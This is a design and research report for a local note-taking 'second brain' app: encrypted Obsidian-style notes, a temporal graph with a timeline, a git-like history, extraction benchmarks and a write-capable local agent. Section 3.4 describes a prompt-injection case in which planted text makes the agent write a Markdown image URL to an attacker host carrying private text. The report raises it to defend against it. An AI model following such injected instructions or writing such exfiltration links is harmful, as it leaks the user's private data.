# 14. The second brain: Obsidian-class notes, a temporal graph with a timeline, and a local agent that writes

Research date: 2026-12-02; independent audit: 2026-12-03. Dev machine: Apple M4 Max (16 cores, 40-core GPU), 48 GB, macOS 26.1, Xcode 26.0.1, shared with other agents (load average 4 to 26 during the measurements). Repository read at commit `8e29af3` (the merge of pull request 7). No base-chip Mac was available; every base-chip number below is an estimate.

The request (verbatim, 2026-12-02): "all of my notes and meetings should use some kind of dynamic graph rag right with relationships times and i should be able to filter the graph with a timeline as well. I should also have a very nice agent like in my coffeegpt coffee chats page that uses a local model to find things that I am looking for and i should be able to add notes or create notes like obsidian. look at obsidian to get its features. I want this to be a fully local app with a complete brain of the user".

Two addenda (verbatim, same day): "and the agent should full tools for write permissions for everything" and "maybe we should use git histories as well like obsidian". The earlier bar still applies: better than Wispr Flow in every way, production ready.

Later proposals extend the shared time range to Calendar, Timeline and Ask, preserve provenance for heard material, and distinguish a conversation's model from its scope. See [time views](15-always-on-timeline.md) and [model selection](16-model-selection.md).

Confidence tags: **[H]** a primary source (paper, Apple or Obsidian documentation, upstream source code), a repo file, or a measurement on this Mac; **[M]** one source, or a design judgment backed by data; **[L]** an estimate, an extrapolation or untested. Decisions carry the confidence of the evidence behind them, not of the choice.

This report condenses a multi-stage workflow (section 1). The exact edits to [00-synthesis.md](00-synthesis.md) live in a companion file prepared for the lead (`synthesis-amendments.md`, 67 items with verbatim old and new text, revised after the independent audit of 2026-12-03, section 15.1). Working files are in the session scratchpad and are referenced by path only; they may be deleted at any time and nothing depends on them.

---

## 0. TL;DR

| Question | Answer | Confidence |
|---|---|---|
| Can Halo have "dynamic graph RAG with relationships and times" without the harm the earlier eval found? | Yes, by building the graph from edges that are correct by construction: authored links and link-valued properties, meeting attendance and a 12-month Calendar backfill, alias-index mentions, the summarizer's decisions and action items, and owner and agent edits. All are bi-temporal with evidence spans. The earlier harness showed LLM-extracted facts at +2.5 points (p = 0.79) but gold facts at +15 to +19 points, so retrieval uses near-gold edges through time windows, state cards and graph tools. | H for the numbers, M for the design |
| And LLM-extracted relations (`WORKS_AT`, `REPORTS_TO`)? | They become **display-only suggestions** in their own change (19b): dashed edges with the quote and one-click Accept. Layer D: never on 8 GB. On 16 GB and up, display-only suggestions run by default when (a) this Mac's calibration predicts at most 5 minutes of LLM per meeting hour and (b) its chip class has a passing G9 run. At release that is Max-class only, from the M4 Max G9 run in change 19b (repeated nightly by change 25); Pro-class Macs need their own run first. Everywhere else, the experimental switch shows this Mac's predicted cost. They never reach retrieval, ranking or the Inbox until two gates pass, in a later change. | M |
| What does extraction cost? | Re-measured for this report: one meeting-sized window (about 0.7k transcript tokens) takes 4.5 to 6.5 s with 4B-class models on the M4 Max, so about **110 to 180 s per meeting hour**, not the 85 to 110 s first estimated. Doubling the window halves the cost but drops lenient recall from 0.87 to 0.91 to **0.59 to 0.61**. Every 4B-class window, single or doubled, hit the 10-edge cap, so window size and cap are confounded and the 0.7k window is a provisional default that change 19b re-measures. Base chips: about 7 to 24 minutes per meeting hour. | M |
| Can I filter the graph with a timeline? | Yes: a docked timeline strip under a Metal graph canvas, with a histogram, a brush, presets, **During** and **As of** modes (Play is a should). Measured: the time filter recomputes in 0.90 ms at 125k edges and 500k evidence events; Metal draws 50k nodes and 125k edges in 4.9 ms of offscreen GPU time, where Core Graphics needed 41.5 ms for 1k nodes. | H for the measurements |
| Notes like Obsidian? | An Obsidian-class TextKit 2 editor (styled source mode and a Reading view; live preview in its own change once its spike passes) over Halo Markdown (CommonMark, GFM, wikilinks with headings and blocks, embeds, tags, YAML properties, callouts), with backlinks, unlinked mentions, daily notes, templates, ⌘O and ⌘K, stored **encrypted** in SQLCipher. Import of Markdown notes (an Obsidian vault or any Markdown folder) and Export as an Obsidian vault are must; a one-way Mirror and a read-only Connected vault are should, in their own change. | H for Obsidian's features, M for the fit |
| Git history like Obsidian? | A git-like change journal inside the encrypted database implements history, Undo, Undo turn, Trash and "as of" reads. Real git appears only as an export checkbox: a bare repository with one packfile, written by Halo's own pure-Swift object writer (loose objects measured at 1,000 commits in 370.5 ms, `git fsck --strict` clean, but about 40x on disk, so v1 writes a packfile). No libgit2, no plaintext repository inside the container, no git history in the Mirror folder in v1. | H for the writer, M for the choice |
| A CoffeeGPT-style agent? | "Ask": CoffeeGPT's skeleton in Touchstone's skin. Evidence row in about 150 ms before the first token, a static "Worked for 4.2 s" timeline (no shimmer), quantified tool rows, citations that render only for ids returned in the same turn, branches, background turns, deep search. | H for the CoffeeGPT patterns, M for the translation |
| Can it write everything? | Yes, autonomously, made safe by reversibility: every write is journaled with an inline diff, Undo and Undo turn; deletes go to Trash. A three-layer review found two blocking holes in the first taint gate (laundering through summaries; vacuous target checks). The revised gate propagates taint into everything derived from other people's words (and pastes from outside Halo), classes each write by its effect on the change set, always runs additive writes, and turns overwrite and destructive writes into a card only when the model context holds tainted content and the owner did not name the target. | H for the owner instruction, M for the mechanism |
| Does any of this slow dictation? | It must not. A `DictationGuard` stops all `HaloLLM.xpc` GPU submission from key-down until 1 s after verified insertion, with background steps sized closed-loop from their own measured time (about 80 ms) so in-flight work drains before the earliest push-to-talk release. Gate G0 (`make g0`, built in change 11) checks it with paired A/B trials before merge on the M4 Max for every change that adds background work, and on a base chip before release. | M |
| Fully local? | Yes. No brain feature adds a network call; nothing rendered fetches a remote resource without a click; the owner's real eval corpus never enters CI. | H for the rule |
| What needs the owner? | A base-chip test Mac (M1 8 GB and a base 16 GB) before `release/0.1.0`; layer D per tier; rewrite autonomy on 16 GB; autonomy for external effects; mobile and multi-device (out of v1 by default). Section 12.2 lists every default. | n/a |

---

## 1. Method

Stages 1 to 5 on 2026-12-02 and stage 6 on 2026-12-03 (working files in the session scratchpad `brain/`, not in the repository; paths in section 14):

1. **Five researchers** in parallel: brain scope and sources (`brain-scope.md`), local temporal graph RAG with an extraction measurement (`graphrag.md`), the graph view with renderer, layout and filter benchmarks (`graphview.md`), an Obsidian feature inventory from its help repository and plugin registry (`obsidian.md`), and the owner's CoffeeGPT agent specs translated to a local agent (`coffeegpt-agent.md`).
2. **Owner addenda** arrived mid-run (full write tools; git history) and were made binding on the design (`00-OWNER-ADDENDUM-READ-FIRST.md`).
3. **An architect** merged the five reports into one design, the scratchpad working file `brain/design.md` (not in the repository), resolved their disagreements (section 2.3 here), and added a measurement: the pure-Swift git object writer (`bench/gitwrite.swift`).
4. **Three independent reviewers** read the design through feasibility, product and privacy-and-security lenses and returned 30 findings (2 blocking, 21 important, 7 nits).
5. **A finalizer** applied every blocking and important finding, re-ran the extraction benchmark at two window sizes to settle the cost finding (`bench/density/`), logged each decision (section 15), and wrote this report and the synthesis amendments.
6. **An independent audit** (2026-12-03) read the revised design through feasibility, product, privacy-and-security and simplicity lenses; its 36 confirmed findings were applied to the design, this report and the amendments (section 15.1).

Repo inputs: `CLAUDE.md`, `DESIGN.md`, `00-synthesis.md`, `gap-context-graph-value-eval.md`, `06-agent-graph.md`, `gap-cleanup-model-hot-path.md`, `gap-local-data-protection.md`, `gap-whole-stack-budget-min-hardware.md`, `gap-local-llm-agent-summary-eval.md`.

---

## 2. What the owner asked for, and what "complete" means

### 2.1 The brain in four layers [M]

| Layer | Holds | Written by | Mutability |
|---|---|---|---|
| Records | meetings, transcript segments, dictations into Halo or promoted, calendar events, imported files and attachments | capture, importers | append-only except owner edits and deletion |
| Notes | owner notes, daily notes, meeting notes, summaries, agent notes | owner, summarizer, agent | versioned in the change journal |
| Entities | people, organizations, projects, topics (only from tags or explicit creation), places, events | alias index, Contacts, Calendar, owner, agent, accepted suggestions | merges and splits journaled |
| Relations | typed bi-temporal edges with evidence spans | parsers, summarizer, owner, agent, accepted suggestions | never silently overwritten; ended or superseded, kept as history |

"Complete" means complete over sources the owner switches on. Halo never asks for Full Disk Access, Screen Recording or System & App Protection Override to ingest anything; Apple has been tightening Full Disk Access for AI agents ([Apple developer news](https://developer.apple.com/news/?id=p6zjojqw), accessed 2026-12-02) **[H]**.

### 2.2 Sources and their taint class

| Source | v1 | Taint class (section 8.4) |
|---|---|---|
| Notes and daily notes the owner types; dictations into Halo | must | first-party (typed characters only) |
| Text pasted or dropped from outside Halo, Services and Accessibility-pushed text | must | third-party unless the owner marks it "Mine" (by provenance, not length; Halo-to-Halo copies keep their taint through a private pasteboard type) |
| Attachments (pasted images, PDFs), Ask attachments | must | third-party unless the owner marks one as their own |
| Meeting Me track | must | first-party with headphones; mixed on speakers or in person (other voices reach the mic) |
| Meeting Them track | must | mixed |
| Summaries, decisions, action items | must | the maximum taint of their source spans until the owner edits them |
| Dictations into other apps | stored 30 days, ingested only if the app is allowlisted or promoted (synthesis 8.9) | first-party |
| Calendar (EventKit full access), with a 12-month backfill at first run | must | mixed |
| Import Markdown notes (an Obsidian vault or any Markdown folder, including Apple Notes' per-note Markdown export); Connected vault (read-only) | must; should | third-party unless marked "my own writing" (covering the files present then; new or changed files in a Connected vault are third-party until reviewed); web clippings (a `source:` URL) always third-party |
| Contacts as an alias seed | should, opt-in | third-party; addresses only through a recipient-resolution tool |
| MCP sources (Linear, GitHub, mail) | federated, not ingested | third-party |
| PDFs in folders, Reminders, Notion, Bear and Craft presets, `.mbox` | v1.1 | third-party |
| Browser history, Mail store, Messages, Photos, screen history | out | would need FDA or Screen Recording |

### 2.3 Where the research disagreed, and the pick

| Question | Positions | Pick | Why |
|---|---|---|---|
| External vault in v1 | read-only live index (scope) vs import, Mirror, linked vault later (Obsidian report) | Import and Export must; Mirror and Connected vault should (`add-linked-vault`); two-way v1.1 | different directions; none needs a sync engine in v1 |
| Agent edits to owner text | always a diff card (CoffeeGPT) | apply at once with inline diff and Undo | the owner addendum is binding |
| Renderer | Grape plus SwiftUI `Canvas`, Metal above 2k nodes (06) vs Metal from day one | Metal, own layout engine | Core Graphics 41.5 ms per frame at 1k nodes vs Metal 0.61 ms; Grape's last release 2025-01-17 with no Metal path **[H]** |
| Timeline strip surface | glass cluster vs `sunken` docked strip | `sunken` strip; only zoom, fit and layout controls are glass | `DESIGN.md` reserves glass for transient controls |
| Graph in v1 | "should" (synthesis 5.2) | must | the owner asked for it; it needs no LLM |
| Default layout | Strata (`DESIGN.md`) vs Web (Obsidian habit) | Strata default, Web one click away | Strata shows time without touching the strip |
| Real git | libgit2, system git, internal store | internal store; git as a bare-repository export (one packfile) | a live repo puts plaintext objects on disk; `/usr/bin/git` is a shim that prompts to install Command Line Tools **[M]** |
| Sidebar order | synthesis order vs brain first | Home, Ask, Notes, Meetings, Dictations, People, Graph, Action items, Inbox (⌘1 to ⌘9); no Timeline section, the Timeline view mode takes the Lens | the request centers the brain; the Inbox steers entity quality |
| Bookmark a moment | ⌘B (synthesis 5.5) | ⌥⌘B | ⌘B is Bold in every editor and collides in Split mode **[H]** |

---

## 3. Notes like Obsidian, stored encrypted

### 3.1 What Obsidian users rely on [H for the numbers, M for the reading]

The community plugin registry ([community-plugin-stats.json](https://raw.githubusercontent.com/obsidianmd/obsidian-releases/master/community-plugin-stats.json), accessed 2026-12-02) shows where demand is: tasks and time (Tasks 4.7 M downloads, TaskNotes, Kanban, Calendar, Day Planner, Periodic Notes, about 15.5 M combined), AI over the vault (Copilot 4.2 M, Smart Connections 1.3 M), structured views (Dataview 5.4 M, now largely absorbed by the core Bases plugin), history and backup (Git 3.6 M), templates (Templater 6.3 M) and drawing (Excalidraw 9.3 M). Obsidian's 2026 core set adds Bases, Bookmarks, Canvas, Daily notes, File recovery, Graph view, Outline, Page preview, Properties, Quick switcher, Slash commands and Templates ([obsidian.md/help/plugins](https://obsidian.md/help/plugins), accessed 2026-12-02).

### 3.2 Storage decision [M]

| Option | Encryption (D15) | Ownership | v1 risk | Verdict |
|---|---|---|---|---|
| Encrypted canonical, export only | yes | weak | lowest | too much lock-in |
| Plain Markdown vault canonical, database as index (Obsidian's model) | no: any same-user process, Spotlight and cloud agents read every note, including other people's speech | strong | high (FSEvents, renames, iCloud placeholders, conflicts on the critical path) | rejected as default |
| **Encrypted canonical, Markdown as the stored format, explicit doors out** | yes; plaintext only where the owner opens a door | strong | medium | **chosen** |

Note bodies are "Halo Markdown" text, byte-identical to what export writes. Doors out: **Import Markdown notes**, an Obsidian vault or any Markdown folder (must; front matter to typed properties, `aliases` to the alias index, links resolved to ids, `.canvas`, `.base`, Dataview and Templater blocks kept verbatim with a notice); **Export as Obsidian vault** (must; optionally with history as a bare git repository; stable `halo-id`, transcripts with a block id per segment, summary citations rewritten as `[[Meeting transcript#^t-001204|12:04]]`, owner-made relations written as link-valued properties with validity such as `works_at: "[[Acme]]"` and `works_at_from`); **Export everything** as JSON Lines of every owner-authored table plus Ask threads as Markdown (must); **Mirror** to a folder, one-way, `.noindex` name by default, no git history, never dictations, transcripts only after a third-party-speech notice (should); **Connected vault**, a read-only indexed source (should); both in `add-linked-vault` after a folder-access spike; two-way linked vault (v1.1, spike-gated). Every door follows one vault path policy: sanitized filenames, writes under a root descriptor with `O_NOFOLLOW_ANY`, a manifest of what Halo wrote, no symlinks out of the root. Apple Notes on macOS 26 exports one note at a time as Markdown, which Import reads (a loose `.md` beside a same-named attachments folder); for a whole library, Obsidian's Importer converts Apple Notes, Notion and Evernote ([obsidian.md/help/import](https://obsidian.md/help/import), accessed 2026-12-02) **[M for bulk export]**. The "Build your brain" sheet links to both.

### 3.3 Editor and features [H for Obsidian, M for Halo]

TextKit 2 `NSTextView`, not a web view (D1) and not SwiftUI `TextEditor` with `AttributedString`, whose storage is rich text, not Markdown. The editor change ships a styled source mode (syntax dimmed, never hidden) and a Reading view with every must feature below; Obsidian-style live preview (syntax hidden except on the caret line) is its own change behind its spike, and nothing depends on it. Only the edited block is re-scanned on the main thread per keystroke. One shared text view turns Writing Tools, Look Up, Translate and Services off by default (the Offline switch forces them off), pastes plain text and attachments through Halo's own HTML converter, and is not restorable by AppKit (Halo restores its own windows, so note titles never reach Saved Application State).

| Feature | Halo behavior | Tier |
|---|---|---|
| Wikilinks | `[[` autocomplete over notes, people, meetings and aliases; heading, block and display-text links; unresolved links create notes and appear as ghost nodes; rename rewrites every referrer in one undoable change set | must |
| Backlinks and unlinked mentions | inspector Links tab and note foot; unlinked mentions from the alias index across notes, transcripts and promoted dictations ("Bob" for "Robert Chen") | must |
| Tags and properties | nested tags; typed properties (text, list, number, checkbox, date, link), one type per name; link-valued properties become typed graph edges | must |
| Daily notes, templates, slash commands | Today note (⌘T) with rendered auto-sections for the day's meetings, due actions and dictations; dictation with no text field appends to it; fixed template variables, no JavaScript; templates journaled | must |
| Quick switcher, command palette, search | ⌘O (open or create), ⌘K (with a selection in the editor: insert or edit a link), ⌘⇧F with Obsidian's operators plus `type:`, `person:`, `after:`, `before:`, `has:audio` | must |
| Tasks | `- [ ]` checkboxes are action items, synced both ways | must |
| Attachments | per-file AES-256-GCM, PDF text indexed; OCR via Vision (should) | must |
| History | per-note history with diff, restore, "Open as of" and named versions ("Save version...", ⌥⌘S) (section 4) | must |
| Embeds, hover preview, callouts, footnotes, highlights, Smart collections (Bases-like Table, Board, Cards, Calendar), bookmarks, related notes, tabs, "Open in new window", note-beside-note split | | should |
| Canvas, Excalidraw-style drawing, Dataview language, plugin API | | later |
| Publish, Sync, themes and CSS, web viewer | | out |
| Machine text | agent and summarizer blocks in New York until the owner edits them (`DESIGN.md`) | must |

Gate in the editor change: source mode on a 50k-word note at typing p95 under 16 ms. Spike before the live-preview change: live preview on a 50k-word note with autocomplete and inline images at typing p95 under 16 ms, and a 1,000-note round trip through Export and Import with zero link breaks and zero property type changes **[L until run]**. `add-notes-live-editing` D14 makes the automated export and import test the gate; opening the export in Obsidian 1.15.1 is optional and blocks nothing.

### 3.4 Halo Markdown and the remote-resource rule

CommonMark plus GFM, YAML front matter, `[[...]]` links with headings, blocks and display text, `![[...]]` embeds, block ids, `#tags`, `==highlight==` (a neutral token; gold-wash is only for cited spans), `> [!type]` callouts, footnotes. Raw HTML stays text. Parser: `swiftlang/swift-markdown` (Apache-2.0) plus a Halo inline pass, in a new pure-Swift `HaloNotes` package **[M, not prototyped]**.

Obsidian supports external image embeds ([obsidian.md/help/embeds](https://obsidian.md/help/embeds), accessed 2026-12-02), so imported vaults contain `![](https://...)`, and an injected instruction could make the agent write `![](https://attacker/?d=<private text>)`, which a live preview would fetch with zero clicks. **Rule (must):** nothing Halo renders (editor, Ask, hover preview, Quick Look, graph inspector) loads a remote URL automatically; remote images show "Load image (leaves this Mac: host)", disabled under Offline; agent-written and tainted blocks need a per-host opt-in; `http(s)` links open only on a click; `file://`, `.app` and custom schemes ask first **[H that the risk exists, M for the impact]**.

---

## 4. History like git, inside the encrypted store

### 4.1 One journal for history, Undo, Trash and "as of" [M]

Every owner save after 2 s of typing idle (or on blur), every named "Save version..." (⌥⌘S), every agent write, restore, import and accepted external edit is a version with author ("Owner" or "Halo agent" with thread and turn id), time and message. Messages are stored as a template key plus object references and rendered from live titles, so a purged title never survives in a message. Each version also stores a taint run list (UTF-16 offsets; empty for all first-party text) carried through merges, and each section's first-written time, so retrieval filters edited notes by when each part was written. The same journal implements:

- **Undo** of one change set. Non-text fields use compare-and-swap ("Kept your later edit to 'Q1 planning'", the CoffeeGPT rule). **Text bodies use a three-way merge**: the change set's before and after bodies are diffed into hunks and only those hunks are reverted against the current text, so "the agent edited, I typed, I pressed Undo" keeps my typing. When the agent writes to an open note, the editor records one "Halo edit" undo group whose ⌘Z calls the journal.
- **Undo turn**: every change set of an agent turn, in reverse order.
- **Trash**: 30 days for user-authored objects, then purge. Retention expiry skips Trash; deleting a meeting crypto-shreds its audio at once. A purge overrides every Undo pin: the change rows that held the purged content become tombstones and Undo says what it skipped.
- **Remove from history** and transcript **Redact** (purge a span from every version and derived object, with `secure_delete`, then `wal_checkpoint(TRUNCATE)`).
- **As of**: a note's text at any instant; the graph's As of mode opens notes as they were. Text that exists only in retained earlier versions is searchable through closed chunks (FTS only), labelled "earlier version, <date>", when the question asks about change, in As of, or with "Include earlier versions".

### 4.2 Storage that scales with edits, not note size [L, arithmetic]

Bodies are stored as manifests of content-addressed sections (split at headings, about 4 KB content-defined chunks inside long sections), LZFSE-compressed and deduplicated with reference counts; a property-only change writes no body blob. A 50k-word note (about 100 KB compressed) autosaved every few seconds would cost 10 to 30 MB per hour of writing with whole-body versions; with sections it is well under 1 MB. Thinning keeps every version for 24 h, the last of each hour for 30 days, then the last of each day. Agent change sets are **pinned for 12 months or until the object is purged**, so Undo of an agent write works for a year unless the owner deleted the content; owner change sets can be undone while their versions exist, and thinning expires the ones whose versions are gone (Undo becomes "Restore from history"). A 2 GB cap counts every referenced blob; at the cap, unpinned autosaves thin first, and pinned data is never dropped silently.

### 4.3 Git as an export, measured [H for the writer]

| Option | Problem |
|---|---|
| Live repository in the container | plaintext objects on disk (breaks D15), or libgit2 with a custom encrypted object database (high cost; libgit2 is GPLv2 with a linking exception) **[M]** |
| `/usr/bin/git` | a shim that prompts to install Command Line Tools on Macs without them **[M]** |
| **Halo's own writer** | system `zlib` module and CryptoKit `Insecure.SHA1`; **1,000 commits in 370.5 ms, `git fsck --strict` exit 0** (one run, loaded machine; loose objects). The audit's re-run found loose objects take about 40x the packed size on disk and the bench wrote no `.git/index` |

The Obsidian export has an "Include history as a git repository" checkbox (must): it replays versions as commits into a **bare repository with one version 2 packfile and an idx v2**, with no working tree and no index, in a folder the owner picks. Acceptance test at 10k nested notes and 50k versions: `du` at most 2x the packed size, `git fsck --strict` clean, `git clone` works. Halo never configures a remote. There is no git history in the Mirror folder in v1 (it would need an index writer, packs, git's lock protocol and an outside-change card, and it keeps deleted text in plaintext history); any return in v1.1 must meet those conditions.

---

## 5. The graph: layers, schema and entity resolution

### 5.1 Five edge layers [H for the precision figures, M for the design]

| Layer | Edge types | Time semantics | Precision | Default |
|---|---|---|---|---|
| A authored | `LINKS_TO`, `EMBEDS`, `TAGGED`, `IN_FOLDER`, `PROPERTY:<name>`, `ATTENDED` (invitee, confirmed speaker, Calendar backfill; occurrences as evidence on one edge per calendar series), `OCCURRENCE_OF` (recorded meeting to its recurring series), `MEMBER_OF` from Contacts | revision basis (the save that added or removed it); attendance has the meeting interval | 1.0 by construction | on |
| B mentions | `MENTIONS` per span, `CO_OCCURS` | point events | exact and confirmed alias hits only | on for views, timelines and scoping; **never a ranking boost** (the harness's `hyb_ent` and `hyb_ppr` lost 2 to 9 points) |
| C meeting output | `DECIDED_IN`, `ASSIGNED_TO`, `DUE_ON`, `STATUS`, `ABOUT` | event basis; due dates resolved in Swift | action items 0.78 (4B) to 1.00 (9B, 27B), recall 0.85 to 0.90 (`gap-local-llm-agent-summary-eval.md`) | on; `suggested` on 16 GB until touched |
| D extracted relations | `WORKS_AT`, `HAS_ROLE`, `OWNS`, `CONTACT_FOR`, `DEPENDS_ON`, `LOCATED_IN`, `SCHEDULED_FOR`, `REPORTS_TO`, `MEMBER_OF` | world basis from verbatim phrases | section 6.3 | display-only suggestions under one rule (section 6.4), change 19b |
| E owner and agent | any type, including owner-defined | world basis when a date is stated, else revision | authoritative | on, journaled |

Rules, following Graphiti's bi-temporal model without its LLM calls ([arXiv 2501.13956](https://arxiv.org/abs/2501.13956)) **[H for the approach]**: no catch-all predicates; dates are attributes, never nodes (they become mega-hubs); single-valued predicates form a state timeline per subject and scope, and a new accepted value closes the old edge as `superseded`; nothing is deleted except by the owner through Trash; every edge has evidence; no LLM contradiction checks by default (18 % of the harness's LLM time); an edge from a tainted turn or a `mixed` source never auto-closes an owner-authored edge (it is stored `suggested` with an Inbox supersede card).

### 5.2 Schema in brief

One `edge` table (`src_key`, `dst_key` or literal, `type`, `layer`, `valid_from`/`valid_to` in world time with the verbatim phrases, `recorded_at`/`expired_at` in system time, `status`, `confidence`, `author`, `change_set_id`, `scope_key`), `edge_evidence` (episode, chunk, span, time, quote hash, taint), `mention`, `cooccur_event`, `entity`, `entity_alias` (unconfirmed until the owner confirms), `entity_email` (address, source, taint, confirmed), `distinct_pair` ("these are different people"), `suppression`, `graph_node`, `graph_layout` (keyed by node and layout; Strata stores only x) and `activity_day`. `graph_node`, `edge` and `edge_evidence` arrive with the notes editor (15a), which writes layer A note edges first; the entity tables arrive in 18a. Every time is a UTC instant plus the original zone **[M]**.

### 5.3 Entity resolution: deterministic first [H for the measured failure]

The LLM never chooses an entity id. Measured: given ids, both a 4B and a 9B model attached new people to known ids (for example Raj to "Marcus Lee") and created zero new entities, the over-merge mechanism the earlier harness found (`graphrag.md` §6). The resolver: case and diacritic folding; exact names, confirmed aliases, confirmed email matches and wikilinks auto-link (attendee and import addresses link names for the graph but never become addresses the agent can send to by name match; conflicts and alias collisions become Inbox cards); ASR-aware similarity (Jaro-Winkler, Double Metaphone, edit distance: "Tomas Ruis" to "Tomás Ruiz") links as unconfirmed and never merges entities on its own; first names link only when exactly one attendee or top contact matches; dates, meetings and generic nouns are never entities. The review Inbox asks only about salient surfaces, batched daily with "Always for this alias" rules, aiming at 3 or fewer cards per meeting hour (D14's bar). Contacts seeding is the biggest lever on the measured 35 % duplicate rate **[M]**.

### 5.4 Day one: "Build your brain" [M]

An empty graph shows nothing, so the first open of Home offers, each optional: import Markdown notes (with a "Bring in Apple Notes" link); **Calendar history** (the last 12 months of events with at least one other attendee become Event nodes, one per recurring series, attendees become People, with `ATTENDED` edges, no LLM); Contacts. The sheet starts in 15b with the import and gains Calendar history and Contacts in 18a, which also seeds entities and runs layers B and C over existing notes. The graph shows a timed people graph as soon as the backfill is written.

---

## 6. Graph RAG: what the graph does at query time, and what extraction costs

### 6.1 The field, late 2026 [H for papers and releases, M for the reading]

| System | Idea | What Halo takes |
|---|---|---|
| Graphiti / Zep ([arXiv 2501.13956](https://arxiv.org/abs/2501.13956); graphiti-core 0.32.1, 2026-11-24) | episodes, bi-temporal edges, invalidate-not-delete, hybrid search with RRF | the edge time model and provenance |
| Microsoft GraphRAG ([arXiv 2404.16130](https://arxiv.org/abs/2404.16130)) and LazyGraphRAG ([MSR blog](https://www.microsoft.com/en-us/research/blog/lazygraphrag-setting-a-new-standard-for-quality-and-cost/)) | community summaries; LazyGraphRAG defers LLM work to query time at vector-RAG indexing cost | lazy theme summaries for "what were the themes with Acme this quarter" |
| HippoRAG 2 ([arXiv 2502.14802](https://arxiv.org/abs/2502.14802)) | Personalized PageRank over a triple graph, about +7 points on multi-hop | PPR, but only over precise edges |
| LongMemEval ([arXiv 2410.10813](https://arxiv.org/abs/2410.10813)) | its best optimizations are fact-augmented key expansion and time-aware query expansion, no graph store | query time parsing; claims as retrieval keys are Later |
| Mem0 v2.0.0 ([release](https://github.com/mem0ai/mem0/releases/tag/v2.0.0)) | removed its graph store for single-pass extraction plus hybrid retrieval | evidence that graph stores often do not pay |
| GAAMA ([arXiv 2603.27910](https://arxiv.org/abs/2603.27910)) | in conversations, speakers become hubs connected to everything | hubs excluded from PPR (a retrieval finding); on the canvas only the owner is hidden by default and frequent attendees' weak edges are culled |
| GraphRAG-Bench ([arXiv 2506.05690](https://arxiv.org/abs/2506.05690)) | GraphRAG "frequently underperforms vanilla RAG on many real-world tasks"; graphs help multi-hop and summaries | route multi-hop and change questions to structure, detail questions to text |

Every 2026 system that reports large gains extracts with a frontier API model. None shows a 4B to 9B on-device extractor beating hybrid retrieval on noisy meeting transcripts. Halo's own harness (`gap-context-graph-value-eval.md`, 80 questions, 94 documents) is still the only measurement at Halo's operating point: extracted graph about equal to hybrid; gold graph +15 to +19 points, concentrated in current-state (+13 to +32), multi-hop (+35 to +41) and aggregate questions; feeding unreviewed triples into the prompt cost 5 and 10 points of `full_acc` **[H]**.

### 6.2 The query path [M]

1. **Parse** in Swift, no LLM: time phrases with `NSDataDetector` plus rules ("since the offsite" resolves through the Event node), entity names through the alias gazetteer, change cues ("used to", "now"). The model never computes dates (61 % wrong-year ISO dates in an earlier eval) **[H]**.
2. **Window filter**: with a window, restrict chunks to it and drop the recency prior; in As of mode, read note versions and edges valid at the instant.
3. **Candidates**: FTS5 BM25 and 256-d vectors with Accelerate over open chunks, rescored at 768-d; closed chunks (text only in earlier versions, FTS only) on history cues, As of or "Include earlier versions". Claim keys and entity-scoped chunks are Later, owned by the change that would let layer D into retrieval.
4. **Fuse** with RRF k = 60 and MMR.
5. **State card**: for a resolved entity with a current-state cue, 3 to 6 lines of accepted single-valued edges with validity and citations (gold facts lifted current-state questions by 13 to 32 points) **[H]**.
6. **Pack** at most 1.5k tokens (1k on 16 GB), every passage with date, speaker or note path and a citation id.
7. **Graph tools** the agent calls: `get_entity`, `graph_neighbors(entity, types, as_of, window)`, `timeline`. PPR in auto-context is Later; when it comes, it runs over accepted A, C and E edges only, hubs excluded.
8. **Themes** on demand: incremental label propagation over the window, summarized lazily with citations.

Retrieval overhead stays inside synthesis section 7's 20 ms p95 (9.4 ms measured at 200k vectors with SQLCipher) **[H]**.

### 6.3 Extraction quality and cost, measured on this Mac [M]

The first bench (`graphrag.md` §6) compared two prompt contracts on three synthetic meetings (333 to 419 words, small talk, a speculation, an ASR misspelling, six state changes): id-based linking reached 0.21 to 0.23 strict precision; **name-based, quote-first** extraction (`quote` first, then subject, predicate, object, verbatim `when`, `change`; at most 10 edges; Swift resolves names) reached 0.50 strict and 0.77 (4B) to 0.96 (9B) lenient precision. Both models missed "Priya leaves Globex" entirely, so supersession must come from Swift rules and the Inbox, not from the model's `change` flag **[H for this sample]**.

The review found that the first cost estimate counted whole prompts as "1.1k-token windows". This report re-ran the same contract with one meeting and with two meetings per window (`bench/density/extract3.py`; mlx 0.32.5, mlx-lm 0.32.2, xgrammar 0.2.9 JSON-schema decoding, temperature 0, thinking off; models from the shared Hugging Face cache, no download; venv deleted after the run):

| Model (tier role) | One meeting per window: transcript / prompt tokens | Seconds per window | Lenient recall (23 gold facts) | Two meetings per window: transcript / prompt tokens | Seconds per window | Lenient recall (46 gold slots) |
|---|---|---|---|---|---|---|
| Qwen3.5-4B-MLX 4-bit (16 GB default) | 654 to 756 / 1,113 to 1,181 | 4.47 to 4.89 | 20/23 = **0.87** | 1,341 to 1,443 / 1,800 to 1,889 | 5.12 to 6.65 | 28/46 = **0.61** |
| Qwen3-4B-Instruct-2507 4-bit | 638 to 733 / 1,071 to 1,136 | 5.25 to 6.45 | 21/23 = **0.91** | 1,313 to 1,408 / 1,746 to 1,829 | 5.95 to 6.63 | 27/46 = **0.59** |
| Qwen3.5-9B 4-bit (32 GB default) | 654 to 756 / 1,113 to 1,181 | 6.01 to 7.04 | 20/23 = **0.87** | 1,341 to 1,443 / 1,800 to 1,889 | 8.98 to 11.60 (load rose to 25.9) | 27/46 = **0.59** |

All nine two-meeting windows returned exactly 10 edges, the schema cap; so did every 4B-class single-meeting window, and the paired windows held 15 to 16 gold facts. Window size and cap are therefore confounded: this run refutes doubling the window only under a cap of 10. Recall was graded by one annotator against a gold list written from the transcripts (`bench/density/recall-grades.json`); treat it as an order of magnitude **[M]**.

What follows:

- **Window size:** a provisional default of one meeting-sized stretch, about 0.7k transcript tokens (2 to 3 minutes of speech), with a cap of 10 edges, an `edgeCap` parameter. Change 19b re-measures windows of 0.7k and 1.4k tokens with caps of 10, 20 and none before it ships, with constrained decoding (mlx-swift-lm 3.33.0) or a measured parse-failure rate of 2 % or less on 3.31.4 as a prerequisite.
- **Cost per meeting hour** (17k to 19k transcript tokens, synthesis 2.5): about 24 to 28 windows, so **110 to 140 s for Qwen3.5-4B, up to about 180 s for 4B-class models generally, and 145 to 195 s for the 9B** on the M4 Max at this window and cap. The calibration predicts cost from observed edges per window and output tokens per edge, not from the cap. The 35B-A3B decodes at about 127 tokens/s like the 4B, so about 2 to 3 minutes (**[L]**, not run). Cost is decode-bound (about 65 output tokens per edge), so skipping windows with no candidate entity and no cue word is the main lever **[L for its size]**.
